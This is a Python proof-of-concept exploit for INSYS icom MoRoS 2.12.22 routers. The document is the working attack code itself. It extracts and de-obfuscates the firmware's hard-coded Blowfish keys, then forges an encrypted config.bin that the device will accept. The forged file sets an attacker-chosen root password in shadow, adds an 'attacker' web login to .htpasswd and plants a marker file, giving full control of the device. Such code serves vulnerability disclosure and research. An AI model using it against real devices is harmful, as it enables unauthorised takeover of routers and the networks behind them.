#!/usr/bin/env python3
"""B06-06 - INSYS icom MoRoS 2.12.22: forge a `config.bin` (type "c" update) with the firmware's
own hard-coded Blowfish key.

Chain reproduced (lib/libmoros.so, vaddr == file offset):
  * sub_68e98(dst, src, len): dst[i] = dst[i-1] ^ src[i], dst[-1] = 0x78   (key de-obfuscation)
  * 0xd5b54  16 obfuscated bytes -> "mu25c89wfvequ19n"   used by cgi_c_update for type 'c' (config)
  * 0xd5e8c  16 obfuscated bytes -> "baicew4Esohph8Ve"   used by cgi_c_update for type 'e' (ExtApp)
  * cgi_c_update:   /cramfs/openssl bf -in /tmp/update/image -out /tmp/z -d -k <key>
  * cgi_c_write_image 'c': tar -zxf -> rm -Rf /etc_flash/* -> cp -a /tmp/etc_flash/* /etc_flash/
                    -> .htpasswd -> /etc_flash/htpasswd_changed

usage: python3 -I forge_config.py --rootfs <extracted rootfs> --out <config.bin> [options]
  --openssl PATH   vendor `openssl` (data partition) run through qemu-user (default: host openssl)
  --qemu STR       quoted command prefix, e.g. "qemu-arm -L <rootfs> -E LD_LIBRARY_PATH=<cramfs dir>"
  --unicorn        also run the vendor's sub_68e98 under Unicorn to derive the keys
"""
import argparse, hashlib, os, random, shlex, shutil, string, subprocess, sys, tarfile, tempfile, warnings

warnings.filterwarnings('ignore', category=DeprecationWarning)
import crypt  # noqa: E402  (DES / MD5-crypt, the formats used by the firmware's htpasswd and shadow)

ap = argparse.ArgumentParser()
ap.add_argument('--rootfs', required=True)
ap.add_argument('--out', required=True)
ap.add_argument('--root-password', default='pwned')
ap.add_argument('--web-user', default='attacker')
ap.add_argument('--web-password', default='attacker')
ap.add_argument('--openssl')
ap.add_argument('--qemu', default='', help='one quoted string: "qemu-arm -L <rootfs> -E LD_LIBRARY_PATH=<dir>"')
ap.add_argument('--unicorn', action='store_true')
a = ap.parse_args()

so = open(os.path.join(a.rootfs, 'lib', 'libmoros.so'), 'rb').read()


def sub_68e98(src, n):                       # re-implementation of the firmware routine
    out, prev = bytearray(), 0x78
    for c in src[:n]:
        prev ^= c
        out.append(prev)
    return bytes(out)


KEY_BLOBS = {'config (type c)': 0xd5b54, 'ExtApp (type e)': 0xd5e8c}
keys = {}
print('[*] de-obfuscating keys from libmoros.so (sub_68e98, seed 0x78)')
for name, off in KEY_BLOBS.items():
    raw = so[off:off + 16]
    keys[name] = sub_68e98(raw, 16)
    print('    %-18s @0x%06x %s -> %r' % (name, off, raw.hex(), keys[name].decode()))
CONFIG_KEY = keys['config (type c)'].decode()

if a.unicorn:
    from unicorn import Uc, UC_ARCH_ARM, UC_MODE_ARM, UC_PROT_ALL
    from unicorn.arm_const import UC_ARM_REG_R0, UC_ARM_REG_R1, UC_ARM_REG_R2, UC_ARM_REG_PC, UC_ARM_REG_SP, UC_ARM_REG_LR
    print('[*] cross-check: executing the vendor routine itself (sub_68e98) under Unicorn')
    BASE, STACK, STOP = 0x10000, 0x7ff00000, 0xfeed0000
    for name, off in KEY_BLOBS.items():
        mu = Uc(UC_ARCH_ARM, UC_MODE_ARM)
        mu.mem_map(BASE, (len(so) + 0xfff) & ~0xfff, UC_PROT_ALL)
        mu.mem_write(BASE, so)
        mu.mem_map(STACK - 0x10000, 0x10000, UC_PROT_ALL)
        DST = STACK - 0x100
        mu.reg_write(UC_ARM_REG_SP, STACK)
        mu.reg_write(UC_ARM_REG_R0, DST)
        mu.reg_write(UC_ARM_REG_R1, BASE + off)
        mu.reg_write(UC_ARM_REG_R2, 16)
        mu.reg_write(UC_ARM_REG_LR, STOP)
        mu.emu_start(BASE + 0x68e98, STOP)
        got = bytes(mu.mem_read(DST, 16))
        print('    unicorn sub_68e98(0x%x, 16) = %r  %s' % (off, got.decode(), 'MATCH' if got == keys[name] else 'MISMATCH'))
        assert got == keys[name]

# ---- build the configuration tree exactly like the device's own export (tar of etc_flash/) ----
tmp = tempfile.mkdtemp(prefix='forge_')
tree = os.path.join(tmp, 'etc_flash')
shutil.copytree(os.path.join(a.rootfs, 'etc'), tree, symlinks=True)
rnd = lambda k: ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(k))
root_hash = crypt.crypt(a.root_password, '$1$' + rnd(8) + '$')
web_hash = crypt.crypt(a.web_password, rnd(2))
open(os.path.join(tree, 'shadow'), 'w').write('root:%s::0:::::\nuser:$1$RZezJ5Zs$Cz7St/2HAbVGzSlFZxNHV/::0:::::\n' % root_hash)
open(os.path.join(tree, '.htpasswd'), 'w').write('%s:%s\n' % (a.web_user, web_hash))
open(os.path.join(tree, 'PWNED_BY_CVE_POC'), 'w').write('forged config.bin accepted by cgi_c_write_image\n')
print('[*] forged tree: default /etc of the firmware + shadow(root) + .htpasswd + marker')
print('    /etc_flash/shadow    root:%s   (password %r)' % (root_hash, a.root_password))
print('    /etc_flash/.htpasswd %s:%s   (password %r)' % (a.web_user, web_hash, a.web_password))
print('    /etc_flash/config_magic = %r' % open(os.path.join(tree, 'config_magic')).read())

tgz = os.path.join(tmp, 'x.gz')
with tarfile.open(tgz, 'w:gz') as tf:
    tf.add(tree, arcname='etc_flash')
print('[*] archive: %s (%d bytes, sha256 %s)' % (os.path.basename(tgz), os.path.getsize(tgz), hashlib.sha256(open(tgz, 'rb').read()).hexdigest()))

QEMU = shlex.split(a.qemu) if a.openssl else []
if a.openssl:
    cmd = QEMU + [a.openssl, 'bf', '-in', tgz, '-out', a.out, '-e', '-k', CONFIG_KEY]
else:
    cmd = ['openssl', 'enc', '-provider', 'legacy', '-provider', 'default', '-bf-cbc', '-e', '-md', 'md5',
           '-in', tgz, '-out', a.out, '-k', CONFIG_KEY]
r = subprocess.run(cmd, capture_output=True, text=True)
sys.stdout.write(r.stderr)
print('[*] encrypt: %s  (rc=%d)' % (' '.join(cmd[:1] + ['...' + a.out]), r.returncode))
blob = open(a.out, 'rb').read()
print('[+] %s: %d bytes, header %r, sha256 %s' % (a.out, len(blob), blob[:8], hashlib.sha256(blob).hexdigest()))

# round trip with the same binary to prove the device-side command succeeds
dec = a.out + '.dec'
if a.openssl:
    cmd = QEMU + [a.openssl, 'bf', '-in', a.out, '-out', dec, '-d', '-k', CONFIG_KEY]
else:
    cmd = ['openssl', 'enc', '-provider', 'legacy', '-provider', 'default', '-bf-cbc', '-d', '-md', 'md5',
           '-in', a.out, '-out', dec, '-k', CONFIG_KEY]
r = subprocess.run(cmd, capture_output=True, text=True)
same = open(dec, 'rb').read() == open(tgz, 'rb').read()
os.unlink(dec)
print('[*] device-side decrypt command rc=%d, plaintext == archive: %s' % (r.returncode, same))
shutil.rmtree(tmp)
